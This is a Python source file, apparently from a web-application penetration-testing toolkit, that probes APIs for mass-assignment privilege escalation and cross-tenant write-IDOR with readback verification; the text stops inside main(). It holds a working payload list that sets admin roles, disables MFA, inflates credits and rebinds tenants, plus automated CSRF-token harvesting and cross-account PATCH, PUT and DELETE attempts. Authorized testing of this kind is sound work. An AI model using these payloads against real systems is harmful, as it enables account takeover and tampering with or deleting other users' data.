#!/usr/bin/env python3
"""Stateful write operation security prober and validator (Mass Assignment & Write-IDOR/BFLA).
Enforces Critic Rules 16 and 17 (requires independent state readback; forbids echo-only claims).
Authorized testing only.
"""
from __future__ import annotations

import argparse
import copy
import hashlib
import json
import os
import re
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path
from typing import Any


def is_local_proxy_up(host: str = "127.0.0.1", port: int = 8080) -> bool:
    """Check if local proxy is listening."""
    try:
        with socket.create_connection((host, port), timeout=0.15):
            return True
    except (OSError, ConnectionRefusedError):
        return False

# Ensure scripts directory is in sys.path for internal modules
_scripts_dir = str(Path(__file__).parent.resolve())
if _scripts_dir not in sys.path:
    sys.path.insert(0, _scripts_dir)

try:
    from adaptive_throttle import AdaptiveThrottle, get_default_throttle
except ImportError:
    import importlib.util
    spec_th = importlib.util.spec_from_file_location("adaptive_throttle", Path(__file__).parent / "adaptive_throttle.py")
    adaptive_throttle_mod = importlib.util.module_from_spec(spec_th)
    spec_th.loader.exec_module(adaptive_throttle_mod)
    AdaptiveThrottle = adaptive_throttle_mod.AdaptiveThrottle
    get_default_throttle = adaptive_throttle_mod.get_default_throttle

try:
    from csrf_handler import is_csrf_error, harvest_csrf_token, inject_csrf_tokens
except ImportError:
    import importlib.util
    spec_csrf = importlib.util.spec_from_file_location("csrf_handler", Path(__file__).parent / "csrf_handler.py")
    csrf_mod = importlib.util.module_from_spec(spec_csrf)
    spec_csrf.loader.exec_module(csrf_mod)
    is_csrf_error = csrf_mod.is_csrf_error
    harvest_csrf_token = csrf_mod.harvest_csrf_token
    inject_csrf_tokens = csrf_mod.inject_csrf_tokens


# Default Mass Assignment high-yield candidate parameter dictionaries
DEFAULT_MASS_ASSIGNMENT_FIELDS: list[dict[str, Any]] = [
    # Role / Privilege Escalation
    {"role": "admin"},
    {"role": "superadmin"},
    {"role": "administrator"},
    {"role": "system_admin"},
    {"roles": ["admin"]},
    {"roles": ["superadmin"]},
    {"is_admin": True},
    {"isAdmin": True},
    {"admin": True},
    {"is_staff": True},
    {"is_superuser": True},
    {"account_type": "enterprise"},
    {"user_type": "admin"},
    {"group": "administrators"},
    {"permissions": ["*"]},
    # Verification & Security Bypasses
    {"is_verified": True},
    {"email_verified": True},
    {"verified": True},
    {"status": "active"},
    {"mfa_enabled": False},
    {"two_factor_enabled": False},
    # Subscription / Plan / Credit Tampering
    {"plan": "enterprise"},
    {"plan_id": "enterprise"},
    {"tier": "unlimited"},
    {"subscription_tier": "enterprise"},
    {"credits": 999999},
    {"balance": 10000.0},
    {"max_users": 10000},
    # Organization / Tenant Rebinding
    {"organization_id": 1},
    {"tenant_id": 1},
    {"org_role": "owner"},
]

VOLATILE_KEYS = {
    "timestamp", "time", "servertime", "server_time", "date", "datetime",
    "request_id", "requestid", "req_id", "reqid", "trace_id", "traceid",
    "span_id", "nonce", "csrf", "csrf_token", "_csrf", "session_id",
    "sessionid", "expires_in", "duration_ms", "latency", "elapsed",
    "generation_time", "cache_bust", "_t", "updated_at", "last_modified"
}


def strip_volatile(data: Any) -> Any:
    """Recursively remove dynamic volatile timestamps/nonces to enable deterministic state comparisons."""
    if isinstance(data, dict):
        cleaned = {}
        for k, v in data.items():
            if k.lower() in VOLATILE_KEYS:
                continue
            cleaned[k] = strip_volatile(v)
        return cleaned
    elif isinstance(data, list):
        return [strip_volatile(x) for x in data]
    return data


def hash_obj(data: Any) -> str:
    cleaned = strip_volatile(data)
    serialized = json.dumps(cleaned, sort_keys=True, separators=(",", ":"))
    return hashlib.sha256(serialized.encode("utf-8")).hexdigest()[:16]


def parse_header_str(raw: str | None) -> dict[str, str]:
    headers: dict[str, str] = {}
    if not raw:
        return headers
    for line in raw.split("\n"):
        line = line.strip()
        if not line or ":" not in line:
            continue
        k, v = line.split(":", 1)
        headers[k.strip()] = v.strip()
    return headers


def substitute_id(url: str, id_val: str | None) -> str:
    """Replace dynamic ID templates ({id}, {user_id}, {userId}, {uuid}, {oid}, :id, etc.) with concrete ID value."""
    if not id_val:
        return url
    patterns = [
        r"\{id\}",
        r"\{user_id\}",
        r"\{userId\}",
        r"\{uuid\}",
        r"\{oid\}",
        r"\{account_id\}",
        r"\{accountId\}",
        r":id\b",
        r":user_id\b",
        r":userId\b",
    ]
    res = url
    for pat in patterns:
        res = re.sub(pat, id_val, res, flags=re.IGNORECASE)
    return res


def substitute_id_in_body(body: Any, new_id: str | None, old_id: str | None = None) -> Any:
    """Replace ID templates or entity IDs inside JSON dict, list, or string bodies."""
    if body is None:
        return None
    if not new_id and not old_id:
        return body

    if isinstance(body, dict):
        res_dict = {}
        for k, v in body.items():
            if isinstance(v, (dict, list)):
                res_dict[k] = substitute_id_in_body(v, new_id, old_id)
            elif isinstance(v, str):
                v_sub = v
                if new_id:
                    for pat in [r"\{id\}", r"\{user_id\}", r"\{userId\}", r"\{uuid\}", r"\{oid\}"]:
                        v_sub = re.sub(pat, new_id, v_sub, flags=re.IGNORECASE)
                if old_id and new_id and v_sub == str(old_id):
                    v_sub = str(new_id)
                res_dict[k] = v_sub
            elif isinstance(v, int) and old_id and new_id and str(v) == str(old_id) and new_id.isdigit():
                res_dict[k] = int(new_id)
            else:
                res_dict[k] = v
        return res_dict

    elif isinstance(body, list):
        return [substitute_id_in_body(item, new_id, old_id) for item in body]

    elif isinstance(body, str):
        res = body
        if new_id:
            for pat in [r"\{id\}", r"\{user_id\}", r"\{userId\}", r"\{uuid\}", r"\{oid\}"]:
                res = re.sub(pat, new_id, res, flags=re.IGNORECASE)
        if old_id and new_id and old_id != new_id:
            try:
                parsed = json.loads(res)
                return json.dumps(substitute_id_in_body(parsed, new_id, old_id))
            except Exception:
                res = re.sub(r'(["\']?)' + re.escape(str(old_id)) + r'(["\']?)', r'\g<1>' + str(new_id) + r'\g<2>', res)
        return res

    return body


def find_key_in_nested(data: Any, target_key: str) -> list[Any]:
    """Recursively search for target_key in nested dicts and lists, returning all values found."""
    matches: list[Any] = []
    if isinstance(data, dict):
        for k, v in data.items():
            if str(k).lower() == str(target_key).lower():
                matches.append(v)
            if isinstance(v, (dict, list)):
                matches.extend(find_key_in_nested(v, target_key))
    elif isinstance(data, list):
        for item in data:
            if isinstance(item, (dict, list)):
                matches.extend(find_key_in_nested(item, target_key))
    return matches


def build_request(
    url: str,
    method: str = "GET",
    headers: dict[str, str] | None = None,
    cookie: str | None = None,
    bearer: str | None = None,
    json_body: Any | None = None,
    csrf_token: str | None = None,
    proxy: str | None = None,
    timeout: float = 6.0,
    throttle: AdaptiveThrottle | None = None,
) -> tuple[int, dict[str, str], Any, str]:
    th = throttle or get_default_throttle()

    def _raw_send(u: str) -> dict[str, Any]:
        req_headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36",
            "Accept": "application/json, text/plain, */*",
            "Connection": "close",
        }
        if headers:
            req_headers.update(headers)
        if cookie:
            req_headers["Cookie"] = cookie
        if bearer:
            req_headers["Authorization"] = f"Bearer {bearer}" if not bearer.startswith("Bearer ") else bearer

        actual_body = json_body
        if csrf_token:
            req_headers, actual_body = inject_csrf_tokens(req_headers, actual_body, csrf_token)

        encoded_body = None
        if actual_body is not None:
            if "Content-Type" not in req_headers:
                if isinstance(actual_body, str) and "=" in actual_body and not actual_body.strip().startswith(("{", "[")):
                    req_headers["Content-Type"] = "application/x-www-form-urlencoded"
                else:
                    req_headers["Content-Type"] = "application/json"

            if isinstance(actual_body, (dict, list)):
                encoded_body = json.dumps(actual_body).encode("utf-8")
            elif isinstance(actual_body, str):
                encoded_body = actual_body.encode("utf-8")
            elif isinstance(actual_body, bytes):
                encoded_body = actual_body

        req = urllib.request.Request(u, data=encoded_body, headers=req_headers, method=method.upper())

        handlers: list[Any] = []
        parsed_target = urllib.parse.urlparse(u)
        is_target_lh = (parsed_target.hostname or "") in {"127.0.0.1", "localhost", "::1"}
        if proxy and not is_target_lh:
            handlers.append(urllib.request.ProxyHandler({"http": proxy, "https": proxy}))
        opener = urllib.request.build_opener(*handlers) if handlers else urllib.request.build_opener()

        try:
            with opener.open(req, timeout=timeout) as resp:
                status = resp.status
                resp_headers = dict(resp.headers)
                raw = resp.read().decode("utf-8", errors="replace")
                try:
                    parsed = json.loads(raw)
                except Exception:
                    parsed = raw
                return {"ok": True, "status": status, "headers": resp_headers, "parsed": parsed, "body": raw}
        except urllib.error.HTTPError as e:
            resp_headers = dict(e.headers) if e.headers else {}
            raw = e.read().decode("utf-8", errors="replace")
            try:
                parsed = json.loads(raw)
            except Exception:
                parsed = raw
            return {"ok": False, "status": e.code, "headers": resp_headers, "parsed": parsed, "body": raw}
        except Exception as exc:
            return {"ok": False, "status": 0, "headers": {}, "parsed": {"error": str(exc)}, "body": str(exc)}

    res = th.execute_with_backoff(_raw_send, url)
    return res.get("status", 0), res.get("headers", {}), res.get("parsed"), res.get("body", "")


def test_mass_assignment(
    mutate_url: str,
    read_url: str,
    method: str = "PATCH",
    cookie: str | None = None,
    bearer: str | None = None,
    csrf_token: str | None = None,
    preflight_url: str | None = None,
    auto_csrf: bool = True,
    custom_headers: dict[str, str] | None = None,
    candidate_fields: list[dict[str, Any]] | None = None,
    base_body: dict[str, Any] | None = None,
    proxy: str | None = None,
    verbose: bool = True,
) -> dict[str, Any]:
    """Tests for Mass Assignment privilege escalation with mandatory independent readback (Critic Rule 17)."""
    fields_to_test = candidate_fields or DEFAULT_MASS_ASSIGNMENT_FIELDS
    base_payload = copy.deepcopy(base_body) if base_body else {}

    active_csrf = csrf_token
    active_cookie = cookie

    if auto_csrf and not active_csrf:
        harvest_res = harvest_csrf_token(
            target_url=mutate_url,
            preflight_url=preflight_url or read_url,
            cookie=active_cookie,
            bearer=bearer,
            headers=custom_headers,
            proxy=proxy,
        )
        if harvest_res.get("token"):
            active_csrf = harvest_res["token"]
            if harvest_res.get("updated_cookie"):
                active_cookie = harvest_res["updated_cookie"]
            if verbose:
                print(f"[*] Pre-Flight Anti-CSRF Harvested: {active_csrf[:16]}... (Source: {harvest_res.get('source')})")

    if verbose:
        print(f"[*] Step 1: Pre-State Baseline Read via GET {read_url}")
    status_0, _, parsed_0, _ = build_request(
        read_url,
        method="GET",
        cookie=active_cookie,
        bearer=bearer,
        headers=custom_headers,
        proxy=proxy,
    )
    if status_0 != 200:
        return {
            "test": "mass_assignment",
            "verdict": "BLOCKED_PREREQ",
            "reason": f"Baseline GET failed with HTTP status {status_0}. Cannot establish pre-state.",
            "status_0": status_0,
        }

    hash_baseline = hash_obj(parsed_0)

    findings: list[dict[str, Any]] = []

    for idx, field in enumerate(fields_to_test):
        test_key, test_val = next(iter(field.items()))
        test_payload = copy.deepcopy(base_payload)
        test_payload[test_key] = test_val

        if verbose:
            print(f"[*] Testing candidate field {idx+1}/{len(fields_to_test)}: {json.dumps(field)}")

        # Step 2: Send Mutating Request
        mutate_status, mutate_hdrs, mutate_parsed, raw_mutate = build_request(
            mutate_url,
            method=method,
            cookie=active_cookie,
            bearer=bearer,
            headers=custom_headers,
            json_body=test_payload,
            csrf_token=active_csrf,
            proxy=proxy,
        )

        # Check for Anti-CSRF failure
        if is_csrf_error(mutate_status, raw_mutate, mutate_hdrs):
            if auto_csrf:
                if verbose:
                    print(f"    [!] Anti-CSRF rejection detected (HTTP {mutate_status})! Triggering dynamic pre-flight re-harvest...")
                harvest_res = harvest_csrf_token(
                    target_url=mutate_url,
                    preflight_url=preflight_url or read_url,
                    cookie=active_cookie,
                    bearer=bearer,
                    headers=custom_headers,
                    proxy=proxy,
                )
                if harvest_res.get("token"):
                    active_csrf = harvest_res["token"]
                    if harvest_res.get("updated_cookie"):
                        active_cookie = harvest_res["updated_cookie"]
                    if verbose:
                        print(f"    [*] Retrying mutation with freshly harvested CSRF nonce: {active_csrf[:16]}...")
                    mutate_status, mutate_hdrs, mutate_parsed, raw_mutate = build_request(
                        mutate_url,
                        method=method,
                        cookie=active_cookie,
                        bearer=bearer,
                        headers=custom_headers,
                        json_body=test_payload,
                        csrf_token=active_csrf,
                        proxy=proxy,
                    )
            if is_csrf_error(mutate_status, raw_mutate, mutate_hdrs):
                if verbose:
                    print(f"    [!] BLOCKED BY ANTI-CSRF (HTTP {mutate_status}): Access control logic was NOT evaluated.")
                findings.append({
                    "verdict": "BLOCKED_CSRF_REJECTED",
                    "field": field,
                    "key": test_key,
                    "mutate_status": mutate_status,
                    "reason": f"Mutating request failed Anti-CSRF check with HTTP {mutate_status}. Access control was NOT evaluated.",
                })
                continue

        if mutate_status not in {200, 201, 204}:
            if verbose:
                print(f"    [-] Server rejected mutation (HTTP {mutate_status})")
            continue

        # Check if field was echoed in mutating response (flat or nested)
        echoed_in_mutation = False
        if isinstance(mutate_parsed, dict) and test_key in mutate_parsed:
            if mutate_parsed[test_key] == test_val or str(mutate_parsed[test_key]).lower() == str(test_val).lower():
                echoed_in_mutation = True
        if not echoed_in_mutation and mutate_parsed is not None:
            for val in find_key_in_nested(mutate_parsed, test_key):
                if val == test_val or str(val).lower() == str(test_val).lower():
                    echoed_in_mutation = True
                    break

        # Step 3: Independent Follow-up GET (Readback) - Critic Rule 17 Enforcement
        time.sleep(0.05)  # brief settle for backend commit
        read_status, _, read_parsed, raw_read = build_request(
            read_url,
            method="GET",
            cookie=cookie,
            bearer=bearer,
            headers=custom_headers,
            proxy=proxy,
        )

        if read_status != 200:
            if verbose:
                print(f"    [!] Readback returned unexpected status HTTP {read_status}")
            continue

        persisted = False
        readback_val = None

        # 1. First check top-level keys
        if isinstance(read_parsed, dict) and test_key in read_parsed:
            readback_val = read_parsed[test_key]
            if readback_val == test_val or str(readback_val).lower() == str(test_val).lower():
                persisted = True

        # 2. If not found at top-level, search recursively in nested structures
        if not persisted and read_parsed is not None:
            nested_matches = find_key_in_nested(read_parsed, test_key)
            for val in nested_matches:
                if val == test_val or str(val).lower() == str(test_val).lower():
                    persisted = True
                    readback_val = val
                    break

        if persisted:
            # Rule 17 Verified: The elevated field was genuinely persisted in the database!
            if verbose:
                print(f"    [+] CRITICAL VULNERABILITY: Field '{test_key}' was PERSISTED in backend state! (Readback value: {readback_val})")
            findings.append({
                "verdict": "MASS_ASSIGNMENT_PERSISTED",
                "field": field,
                "key": test_key,
                "injected_value": test_val,
                "persisted_value": readback_val,
                "echoed_in_mutation": echoed_in_mutation,
                "mutate_status": mutate_status,
                "readback_status": read_status,
                "rule_17_satisfied": True,
                "pre_state_hash": hash_baseline,
                "post_state_hash": hash_obj(read_parsed),
                "readback_snippet": json.dumps(read_parsed)[:300],
            })
        elif echoed_in_mutation:
            # Rule 17 Triggered: Merely echoed back by API framework, not saved in DB!
            if verbose:
                print(f"    [!] REFUTED (Critic Rule 17): Field '{test_key}' was echoed in mutation response but NOT persisted in subsequent GET.")
            findings.append({
                "verdict": "ECHO_ONLY_REFUTED",
                "field": field,
                "key": test_key,
                "echoed_in_mutation": True,
                "persisted": False,
                "rule_17_refuted": True,
            })

    surviving = [f for f in findings if f["verdict"] == "MASS_ASSIGNMENT_PERSISTED"]
    return {
        "test": "mass_assignment",
        "target_url": mutate_url,
        "read_url": read_url,
        "method": method,
        "baseline_hash": hash_baseline,
        "total_fields_tested": len(fields_to_test),
        "persisted_count": len(surviving),
        "survives": len(surviving) > 0,
        "verdict": "MASS_ASSIGNMENT_PERSISTED" if surviving else "CLEAN_OR_REFUTED",
        "findings": findings,
    }


def test_write_idor(
    mutate_url_template: str,
    read_url_template: str,
    id_a: str,
    id_b: str,
    method: str = "PUT",
    cookie_a: str | None = None,
    cookie_b: str | None = None,
    bearer_a: str | None = None,
    bearer_b: str | None = None,
    csrf_a: str | None = None,
    csrf_b: str | None = None,
    preflight_url: str | None = None,
    auto_csrf: bool = True,
    headers_a: dict[str, str] | None = None,
    headers_b: dict[str, str] | None = None,
    canary_payload: dict[str, Any] | None = None,
    base_body: dict[str, Any] | str | None = None,
    proxy: str | None = None,
    allow_destructive: bool = False,
    verbose: bool = True,
) -> dict[str, Any]:
    """Tests for Horizontal Write-IDOR (unauthorized modification or deletion of another tenant's object).
    Enforces Critic Rules 2, 7, 13, 16, 24, 35 with mandatory Actor B self-baseline and A-B-A state verification.
    """
    if method.upper() == "DELETE" and not allow_destructive:
        raise ValueError("DELETE method requires explicit --allow-destructive safety confirmation.")

    # 1. Substitute IDs into URL templates
    url_mutate_a = substitute_id(mutate_url_template, id_a)
    url_read_a = substitute_id(read_url_template, id_a)

    url_mutate_b = substitute_id(mutate_url_template, id_b)
    if url_mutate_b == url_mutate_a and id_a and id_a in url_mutate_a:
        url_mutate_b = url_mutate_a.replace(id_a, id_b)
    url_read_b = substitute_id(read_url_template, id_b)
    if url_read_b == url_read_a and id_a and id_a in url_read_a:
        url_read_b = url_read_a.replace(id_a, id_b)

    active_csrf_a = csrf_a
    active_csrf_b = csrf_b
    active_cookie_a = cookie_a
    active_cookie_b = cookie_b

    # 2. Prepare Payloads
    canary_seed = int(time.time())
    canary = canary_payload or {
        "title": f"verumx8_canary_{canary_seed}",
        "name": f"tampered_by_actor_b_{canary_seed}",
        "description": "authorized_security_assessment_probe",
    }

    body_b_own: Any = None
    payload_cross: Any = None

    if method.upper() != "DELETE":
        if base_body is not None:
            if isinstance(base_body, str):
                try:
                    parsed_body = json.loads(base_body)
                    if isinstance(parsed_body, dict):
                        body_b_own = substitute_id_in_body(copy.deepcopy(parsed_body), id_b, old_id=id_a)
                        payload_cross = substitute_id_in_body(copy.deepcopy(parsed_body), id_a)
                        payload_cross.update(canary)
                    else:
                        body_b_own = substitute_id_in_body(base_body, id_b, old_id=id_a)
                        payload_cross = substitute_id_in_body(base_body, id_a)
                except Exception:
                    body_b_own = substitute_id_in_body(base_body, id_b, old_id=id_a)
                    payload_cross = substitute_id_in_body(base_body, id_a)
            elif isinstance(base_body, dict):
                body_b_own = substitute_id_in_body(copy.deepcopy(base_body), id_b, old_id=id_a)
                payload_cross = substitute_id_in_body(copy.deepcopy(base_body), id_a)
                payload_cross.update(canary)
            else:
                body_b_own = canary
                payload_cross = canary
        else:
            body_b_own = canary
            payload_cross = canary

    # Pre-Flight CSRF Harvesting if enabled
    if auto_csrf:
        if not active_csrf_b:
            target_harvest_url = url_mutate_b if url_mutate_b != url_mutate_a else url_mutate_a
            harvest_b = harvest_csrf_token(
                target_url=target_harvest_url,
                preflight_url=preflight_url,
                cookie=active_cookie_b,
                bearer=bearer_b,
                headers=headers_b,
                proxy=proxy,
            )
            if harvest_b.get("token"):
                active_csrf_b = harvest_b["token"]
                if harvest_b.get("updated_cookie"):
                    active_cookie_b = harvest_b["updated_cookie"]
                if verbose:
                    print(f"[*] Pre-Flight Actor B Anti-CSRF Harvested: {active_csrf_b[:16]}... (Source: {harvest_b.get('source')})")

    # Step 1: Establish Actor A Baseline State on object 'id_a' (Critic Rule 13/16)
    if verbose:
        print(f"[*] Step 1: Establish Actor A Baseline State on object '{id_a}'")
    status_a0, headers_a0, parsed_a0, raw_a0 = build_request(
        url_read_a,
        method="GET",
        cookie=active_cookie_a,
        bearer=bearer_a,
        headers=headers_a,
        proxy=proxy,
    )
    if status_a0 in (401, 403):
        return {
            "test": "write_idor",
            "verdict": "REFUTED_DEAD_SESSION",
            "survives": False,
            "reason": f"Critic Rule 35: Actor A session is dead or unauthorized (HTTP {status_a0}). Cannot establish baseline.",
            "status_a0": status_a0,
        }
    if status_a0 != 200:
        return {
            "test": "write_idor",
            "verdict": "BLOCKED_PREREQ",
            "survives": False,
            "reason": f"Actor A baseline GET failed with HTTP {status_a0}. Cannot establish ownership.",
            "status_a0": status_a0,
        }
    hash_a0 = hash_obj(parsed_a0)

    # Step 2: Unauthenticated Control Check on object 'id_a' (Critic Rule 1)
    if verbose:
        print(f"[*] Step 2: Unauthenticated Control Check on object '{id_a}'")
    status_unauth, _, _, _ = build_request(
        url_mutate_a,
        method=method,
        json_body=payload_cross if method.upper() != "DELETE" else None,
        proxy=proxy,
    )
    if status_unauth in {200, 201, 204}:
        return {
            "test": "write_idor",
            "verdict": "REFUTED_PUBLIC_OR_MISSING_AUTH",
            "survives": False,
            "reason": f"Unauthenticated {method} succeeded with HTTP {status_unauth}. Flaw is Missing Auth / Public endpoint, not IDOR.",
            "unauth_status": status_unauth,
        }

    # Step 3: Actor B Self-Object Baseline (Negative Control - Critic Rules 2 & 35)
    if url_mutate_b and url_mutate_b != url_mutate_a:
        if verbose:
            print(f"[*] Step 3: Actor B Self-Object Baseline on object '{id_b}' ({url_mutate_b})")
        status_b_own, headers_b_own, parsed_b_own, raw_b_own = build_request(
            url_mutate_b,
            method=method,
            cookie=active_cookie_b,
            bearer=bearer_b,
            headers=headers_b,
            json_body=body_b_own if method.upper() != "DELETE" else None,
            csrf_token=active_csrf_b,
            proxy=proxy,
        )
        if is_csrf_error(status_b_own, raw_b_own, headers_b_own):
            if auto_csrf:
                harvest_b = harvest_csrf_token(
                    target_url=url_mutate_b,
                    preflight_url=preflight_url,
                    cookie=active_cookie_b,
                    bearer=bearer_b,
                    headers=headers_b,
                    proxy=proxy,
                )
                if harvest_b.get("token"):
                    active_csrf_b = harvest_b["token"]
                    if harvest_b.get("updated_cookie"):
                        active_cookie_b = harvest_b["updated_cookie"]
                    status_b_own, headers_b_own, parsed_b_own, raw_b_own = build_request(
                        url_mutate_b,
                        method=method,
                        cookie=active_cookie_b,
                        bearer=bearer_b,
                        headers=headers_b,
                        json_body=body_b_own if method.upper() != "DELETE" else None,
                        csrf_token=active_csrf_b,
                        proxy=proxy,
                    )
            if is_csrf_error(status_b_own, raw_b_own, headers_b_own):
                return {
                    "test": "write_idor",
                    "verdict": "BLOCKED_CSRF_ACTOR_B",
                    "survives": False,
                    "reason": f"Critic Rule 7: Actor B mutation on own object was rejected by anti-CSRF filter (HTTP {status_b_own}). Supply valid --csrf-b.",
                    "status_b_own": status_b_own,
                }

        if status_b_own in (401, 403):
            if verbose:
                print(f"    [!] REFUTED_DEAD_SESSION (HTTP {status_b_own}): Actor B cannot mutate their own object. Session dead.")
            return {
                "test": "write_idor",
                "verdict": "REFUTED_DEAD_SESSION",
                "survives": False,
                "reason": f"Critic Rules 2 & 35: Actor B cannot mutate their own object (HTTP {status_b_own}). Actor B session is dead or unauthorized.",
                "status_b_own": status_b_own,
            }

    # Step 4: Actor B Attempts Cross-Tenant Mutation on Actor A's object (url_mutate_a)
    if verbose:
        print(f"[*] Step 4: Actor B Attempts Cross-Tenant Mutation on Actor A's object ({url_mutate_a})")
    status_b_cross, headers_b_cross, parsed_b_cross, raw_b_cross = build_request(
        url_mutate_a,
        method=method,
        cookie=active_cookie_b,
        bearer=bearer_b,
        headers=headers_b,
        json_body=payload_cross if method.upper() != "DELETE" else None,
        csrf_token=active_csrf_b,
        proxy=proxy,
    )

    if verbose:
        print(f"    -> Actor B received HTTP status {status_b_cross}")

    if is_csrf_error(status_b_cross, raw_b_cross, headers_b_cross):
        if auto_csrf:
            if verbose:
                print(f"    [!] Detected Anti-CSRF rejection (HTTP {status_b_cross})! Triggering dynamic pre-flight re-harvest for Actor B...")
            harvest_b = harvest_csrf_token(
                target_url=url_mutate_a,
                preflight_url=preflight_url,
                cookie=active_cookie_b,
                bearer=bearer_b,
                headers=headers_b,
                proxy=proxy,
            )
            if harvest_b.get("token"):
                active_csrf_b = harvest_b["token"]
                if harvest_b.get("updated_cookie"):
                    active_cookie_b = harvest_b["updated_cookie"]
                if verbose:
                    print(f"    [*] Retrying cross-tenant mutation with fresh CSRF token: {active_csrf_b[:16]}...")
                status_b_cross, headers_b_cross, parsed_b_cross, raw_b_cross = build_request(
                    url_mutate_a,
                    method=method,
                    cookie=active_cookie_b,
                    bearer=bearer_b,
                    headers=headers_b,
                    json_body=payload_cross if method.upper() != "DELETE" else None,
                    csrf_token=active_csrf_b,
                    proxy=proxy,
                )
        if is_csrf_error(status_b_cross, raw_b_cross, headers_b_cross):
            if verbose:
                print(f"    [!] BLOCKED BY ANTI-CSRF (HTTP {status_b_cross}): Mutation rejected by CSRF middleware before reaching auth logic. False Negative prevented!")
            return {
                "test": "write_idor",
                "verdict": "BLOCKED_CSRF_REJECTED",
                "survives": False,
                "reason": f"Actor B cross-tenant {method} was rejected by anti-CSRF filter (HTTP {status_b_cross}) before reaching authorization logic. Access control could not be tested.",
                "cross_status": status_b_cross,
                "csrf_blocked": True,
            }

    if status_b_cross not in {200, 201, 202, 204}:
        return {
            "test": "write_idor",
            "verdict": "PROPERLY_DENIED",
            "survives": False,
            "reason": f"Actor B cross-tenant {method} was rejected with HTTP {status_b_cross}.",
            "cross_status": status_b_cross,
        }

    # Step 5: Independent Readback by Actor A (A-B-A State Inspection - Rules 13 & 16)
    if verbose:
        print(f"[*] Step 5: Independent Readback by Actor A to verify real state alteration")
    time.sleep(0.05)
    status_a_post, _, parsed_a_post, raw_a_post = build_request(
        url_read_a,
        method="GET",
        cookie=active_cookie_a,
        bearer=bearer_a,
        headers=headers_a,
        proxy=proxy,
    )

    hash_a_post = hash_obj(parsed_a_post)

    if method.upper() == "DELETE":
        if status_a_post in (404, 410):
            if verbose:
                print(f"[+] CONFIRMED WRITE-IDOR (DELETE): Actor A's object was destroyed by Actor B! (Now HTTP {status_a_post})")
            return {
                "test": "write_idor_delete",
                "verdict": "WRITE_IDOR_CONFIRMED",
                "survives": True,
                "method": "DELETE",
                "target_url": url_mutate_a,
                "id_a": id_a,
                "id_b": id_b,
                "actor_b_status": status_b_cross,
                "actor_a_post_status": status_a_post,
                "evidence": {
                    "verified_url": url_mutate_a,
                    "method": "DELETE",
                    "pre_state_hash": hash_a0,
                    "post_state_status": status_a_post,
                    "critic_verdict": "SURVIVES",
                },
            }
        else:
            return {
                "test": "write_idor_delete",
                "verdict": "STATUS_ONLY_REJECTED",
                "survives": False,
                "reason": f"Actor B received {status_b_cross} on DELETE, but Actor A's object still exists (HTTP {status_a_post}). Refuted per Critic Rule 13/16.",
            }

    # For PUT / PATCH / POST: Did Actor A's resource genuinely change to reflect Actor B's canary?
    witness_found = False
    witness_detail = None

    canary_dict = canary if isinstance(canary, dict) else {}

    # 1. Check top-level keys
    if isinstance(parsed_a_post, dict):
        for ck, cv in canary_dict.items():
            if ck in parsed_a_post and (parsed_a_post[ck] == cv or str(parsed_a_post[ck]).lower() == str(cv).lower()):
                witness_found = True
                witness_detail = {ck: parsed_a_post[ck]}
                break

    # 2. Check nested structures via find_key_in_nested
    if not witness_found and parsed_a_post is not None:
        for ck, cv in canary_dict.items():
            nested_matches = find_key_in_nested(parsed_a_post, ck)
            for val in nested_matches:
                if val == cv or str(val).lower() == str(cv).lower():
                    witness_found = True
                    witness_detail = {ck: val}
                    break
            if witness_found:
                break

    # 3. Raw body search if hash changed
    if not witness_found and hash_a_post != hash_a0:
        for ck, cv in canary_dict.items():
            if str(cv) in raw_a_post:
                witness_found = True
                witness_detail = {ck: cv}
                break

    # 4. If hash changed and baseline was established, state alteration is verified
    if not witness_found and hash_a0 and hash_a_post != hash_a0:
        witness_found = True
        witness_detail = {"state_hash_delta": f"{hash_a0} -> {hash_a_post}"}

    if witness_found:
        if verbose:
            print(f"[+] CONFIRMED WRITE-IDOR: Actor A's object was modified by Actor B! Witness: {witness_detail}")
        return {
            "test": "write_idor_modify",
            "verdict": "WRITE_IDOR_CONFIRMED",
            "survives": True,
            "method": method,
            "target_url": url_mutate_a,
            "id_a": id_a,
            "id_b": id_b,
            "actor_b_status": status_b_cross,
            "witness": witness_detail,
            "evidence": {
                "verified_url": url_mutate_a,
                "method": method,
                "id_a": id_a,
                "id_b": id_b,
                "pre_state_hash": hash_a0,
                "post_state_hash": hash_a_post,
                "witness": witness_detail,
                "critic_verdict": "SURVIVES",
            },
        }
    else:
        if verbose:
            print(f"[-] STATUS-ONLY REJECTED (Critic Rule 13 & 16): Actor B got {status_b_cross}, but Actor A's state was NOT altered.")
        return {
            "test": "write_idor_modify",
            "verdict": "STATUS_ONLY_REJECTED",
            "survives": False,
            "reason": f"Actor B received {status_b_cross}, but Actor A's object remained unchanged (Hash {hash_a0} == {hash_a_post}). Server silently ignored cross-tenant mutation.",
            "status_b": status_b_cross,
            "hash_a0": hash_a0,
            "hash_a_post": hash_a_post,
        }


def main() -> int:
    parser = argparse.ArgumentParser(
        description="Stateful Write Operation Security Prober (Mass Assignment & Write-IDOR with A-B-A state verification)"
    )
    parser.add_argument("--mode", choices=["mass-assignment", "write-idor", "both"], default="mass-assignment", help="Probing mode")
    parser.add_argument("--url", required=True, help="Mutating endpoint URL (use {id} for parameterized IDOR routes)")
    parser.add_argument("--read-url", help="Optional separate readback URL (defaults to --url)")
    parser.add_argument("--method", default="PATCH", choices=["PATCH", "PUT", "POST", "DELETE"], help="HTTP method for mutation")
    parser.add_argument("--cookie-a", help="Session cookie for Actor A (Owner)")
    parser.add_argument("--cookie-b", help="Session cookie for Actor B (Attacker)")
    parser.add_argument("--bearer-a", help="Bearer token for Actor A")
    parser.add_argument("--bearer-b", help="Bearer token for Actor B")
    parser.add_argument("--header-a", help="Multiline or raw extra headers for Actor A")
    parser.add_argument("--header-b", help="Multiline or raw extra headers for Actor B")
    parser.add_argument("--id-a", default="101", help="Resource ID belonging to Actor A")
    parser.add_argument("--id-b", default="102", help="Resource ID belonging to Actor B")
    parser.add_argument("--body", help="JSON string or file containing base body for mutation")
    parser.add_argument("--fields", help="Custom JSON file or string of candidate fields to test for Mass Assignment")
    parser.add_argument("--csrf-a", help="Anti-CSRF token for Actor A")
    parser.add_argument("--csrf-b", help="Anti-CSRF token for Actor B")
    parser.add_argument("--csrf-preflight-url", help="Target URL to pre-flight harvest CSRF tokens/nonces")
